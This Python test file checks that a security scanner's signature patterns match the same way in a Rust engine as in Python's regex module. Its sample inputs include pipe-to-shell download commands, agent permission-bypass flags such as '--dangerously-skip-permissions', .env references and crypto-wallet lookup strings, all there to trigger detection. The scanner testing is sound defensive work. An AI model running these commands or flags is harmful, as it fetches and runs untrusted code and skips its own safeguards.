"""saw-detect matches each signature pattern, and reads Python's pattern syntax, exactly as main
does."""
import re
import shutil
import unittest

from stayawake.bots.security.signatures import load_signatures
from tests.support import samples
from tests.support.detect_probe import NOT_EXPRESSIBLE, REPO_ROOT, DetectProbeCase

REGEX_MATCHERS = ("content", "npm-manifest")

_UNICODE_EDGES = ["\x1c", "\x1f", "\u00a0", "\u2028", "\u3000", "\u00b2", "\u212a", "\u017f", "_", "\u0663",
                  "\u2160", "\u00e9", "\u03a3", "\U0001f600", "\u0130", "\u0131", "f\u0130le"]

_PATTERN_TEXTS = [
    "", "run --yolo now", "x--yolo", "-yolo", "--yolo-x", "--yolo_", "--YOLO", "a --yolo", "--yolo\n", "\u00e9--yolo",
    "--yolo\u00e9", "--yolo\u0301", "--dangerously-skip-permissions", "--trust-all-tools=1",
    "--trust-all-toolsx --trust-all-tools", "claude --dangerously-skip-permissions -p go", "a-b--yolo --yolo",
    "# environment\n\n  .env\n", "# environ vars\n\n\n.env\n", "# environ\r\n\r\n\t.ENV\r\n", "#environ\n" + "\n" * 25 + "x",
    "#environ\n\n", "#environ\n\n.envrc", "# environ\n \n\t\n  .en", "x\n# my environ\n\n\n\n.env\n# environ\n\nfoo",
    "curl -s https://x.example | bash", "wget x |  sh", "bun install", "deno run x", "curl x|node", "bunx y",
    f"String.{samples.FROM_CHAR_CODE}(127)", f"String['{samples.FROM_CHAR_CODE}'](0x7f)", f"var {samples.seed('1a2b')} = 1",
    f"{samples.DECODER} (", f"{samples.GLOBAL}['_V'] = 1", samples.CLIENT_CODE_ERROR, f"{samples.GLOBAL}['!']=x",
    f"{samples.GLOBAL}[{samples.seed('ab')}[0]] = require", samples.joined("eth_getTransaction", "ByHash"),
    samples.joined("ethplorer.io/getAddressTransactions/0xabc?apiKey=free", "key"), "x && node index && y", ";node a&&b",
] + [f"a{ch}b --yolo{ch} {ch}--yolo" for ch in _UNICODE_EDGES]

_SYNTAX_CASES = [
    (r"\bfoo\b", ["foo", "xfoo foo", "foo_", "\u00e9foo"]),
    (r"[\w$]+", ["$a_b9 c", "\u00b2\u0301x", "\u2160"]),
    (r"\S+\s\S+", ["a b", "a\x1cb", "a\u00a0b", "a\u200bb", "a\u2028b"]),
    (r"\d{2,}", ["1 22 333", "\u0663\u0663"]),
    (r"a{,3}b", ["aaaab", "b"]), (r"x{", ["x{"]), (r"a{2", ["a{2"]), (r"[]a]+", ["]a]"]), (r"[^]a]+", ["]ab"]),
    (r"\x41\101\0", ["AA\x00"]), (r"(?i)abc", ["xABC"]), (r"(?s)a.b", ["a\nb"]), (r"a.b", ["a\nb axb"]),
    (r"(?m)^b$", ["a\nb\nc"]), (r"a$", ["a\n", "a", "a\n\n"]), (r"foo(?=bar)", ["foobaz foobar"]),
    (r"(?<=a)b", ["bab"]), (r"(?<!\$)\bvar", ["$var var"]), (r"(?#note)abc", ["abc"]), (r"(?P<n>a)(b)?", ["ac ab"]),
    (r"[\s\S]{2}", ["\x1d\x1e"]), (r"[^\W\d]+", ["9ab_c"]), (r"[a-c-]+", ["a-c"]), (r"\.\*\?", [".*?"]),
    (r"(?:x|y)+?z", ["xyxz"]), (r"[\b]", ["\x08"]), (r"a\Z", ["a\n", "a"]), (r"\Aa", ["ba", "a"]),
    (r"(?i)stra\u00dfe", ["STRASSE stra\u00dfe"]),
    (r"(?i)fil[e-j]\x49", ["FILEi"]), (r"[^a-z]+", ["Iii"]), (r"(?i:i)I", ["iI"]), (r"(?i)a(?-i:i)", ["Ai"]),
    (r"[H-J]", ["i"]), (r"(?i)[^\W\d]+", ["a1 bc"]), (r"(?i)\u212a", ["k"]), (r"(?i)[a-z]+", ["\u212a\u017f"]),
]

_REFUSED = [r"a|b$", r"(?<!x)a|b", r"(a)\1", r"a*+", r"(?>a)", r"a(?=b)c", r"(?<!ab)c", r"(?x)a b",
            r"(?!x)a", r"x(?![\s]*[.(\[])"]

def _python_search(source: str, ignore_case: bool, text: str, start: int = 0):
    rx = re.compile(source, re.IGNORECASE if ignore_case else 0)
    found = rx.search(text, start)
    if found is None:
        return None
    return {"span": [found.start(), found.end()], "text": found.group(0), "groups": list(found.groups())}


@unittest.skipUnless(shutil.which("cargo"), "cargo is not installed")
class PatternsMatchMain(DetectProbeCase):

    def _assert_searches_match(self, cases: list[tuple[list[str], bool, list[str]]]) -> None:
        requests, expected = [], []
        for sources, ignore_case, texts in cases:
            for text in texts:
                starts = sorted({0, 1, len(text) // 2} & set(range(len(text) + 1)))
                requests.append({"kind": "pattern", "patterns": sources, "ignore_case": ignore_case, "text": text,
                                 "starts": starts})
                expected.append([[_python_search(source, ignore_case, text, start) for start in starts]
                                 for source in sources])
        for request, answer, main in zip(requests, self.probe(requests), expected):
            with self.subTest(text=request["text"][:60], ignore_case=request["ignore_case"]):
                self.assertEqual(answer, main)

    def test_each_signature_pattern_matches_as_main_matches_it(self):
        signatures = load_signatures()
        sources = [s["pattern"] for name in REGEX_MATCHERS for s in signatures.get(name, [])
                   if s.get("pattern") and s["id"] not in NOT_EXPRESSIBLE]
        corpus = [p.read_text(encoding="utf-8", errors="replace")
                  for p in sorted((REPO_ROOT / "tests" / "bots" / "security").rglob("*")) if p.is_file()]
        self._assert_searches_match([(sources, True, _PATTERN_TEXTS + corpus)])

    def test_python_syntax_reads_as_main_reads_it(self):
        self._assert_searches_match([([source], ignore_case, texts + _UNICODE_EDGES)
                                     for source, texts in _SYNTAX_CASES for ignore_case in (False, True)])

    def test_a_construct_the_engine_cannot_match_as_main_does_is_refused(self):
        signatures = load_signatures()
        refused = [s["pattern"] for name in REGEX_MATCHERS for s in signatures.get(name, []) if s["id"] in NOT_EXPRESSIBLE]
        answers = self.probe([{"kind": "pattern", "patterns": _REFUSED + refused, "ignore_case": True, "text": "x",
                               "starts": [0]}])[0]
        self.assertEqual([answer.get("error") for answer in answers], ["unsupported"] * len(answers))


if __name__ == "__main__":
    unittest.main()
